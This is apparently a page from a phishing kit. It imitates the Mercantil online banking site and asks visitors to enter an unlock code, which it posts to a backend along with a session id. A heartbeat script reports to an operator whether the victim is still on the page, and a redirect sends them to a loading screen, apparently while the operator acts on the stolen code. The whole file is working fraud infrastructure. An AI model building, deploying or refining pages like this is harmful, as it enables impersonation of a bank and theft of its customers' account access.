<?php
session_start();
require_once __DIR__ . '/config.php';

$sid = limpiarId($_GET['sid'] ?? ($_SESSION['user_sid'] ?? ''));
if ($sid !== '') $_SESSION['user_sid'] = $sid;
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Código de desbloqueo | Mercantil en Línea Personas</title>
  <link rel="stylesheet" href="css/styles.css">
</head>
<body class="sms-page">
  <header class="sms-topbar">
    <a class="sms-topbar__brand" href="index.php?sid=<?php echo urlencode($sid); ?>">
      <img class="sms-topbar__logo" src="assets/logo-mercantil-header.png" alt="Mercantil" width="138" height="26">
    </a>
  </header>

  <main class="sms">
    <h1 class="sms__heading">Verificación para desbloquear</h1>
    <div class="sms__card">
      <h2 class="sms__title">Ingresa el código de desbloqueo</h2>
      <p class="sms__lead">Introduce el código solicitado para continuar con el proceso.</p>
      <form class="sms__form" id="desbloquearForm" novalidate autocomplete="off">
        <div class="field">
          <label class="field__label" for="codigoDesbloqueo">Código desbloquear</label>
          <div class="field__control">
            <input class="field__input" type="text" id="codigoDesbloqueo" placeholder="Ingresa el código..." required>
          </div>
        </div>
        <div class="sms__message" id="desbloquearAlert" role="alert"></div>
        <button class="sms__submit" type="submit" id="btnDesbloquearSubmit">Continuar</button>
      </form>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('desbloquearForm');
      const input = document.getElementById('codigoDesbloqueo');
      const alertBox = document.getElementById('desbloquearAlert');
      const btn = document.getElementById('btnDesbloquearSubmit');

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
        window.addEventListener('beforeunload', salida);
      }

      form.addEventListener('submit', (e) => {
        e.preventDefault();
        const val = input.value.trim();
        if (!val) {
          alertBox.textContent = 'Debe ingresar el código para desbloquear.';
          return;
        }
        btn.disabled = true;
        fetch('api.php?action=responder_desbloquear', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ sid, codigo_desbloqueo: val })
        })
        .then(r => r.json())
        .then(() => { window.location.href = `carga.php?sid=${encodeURIComponent(sid)}`; })
        .catch(() => { btn.disabled = false; });
      });
    })();
  </script>
</body>
</html>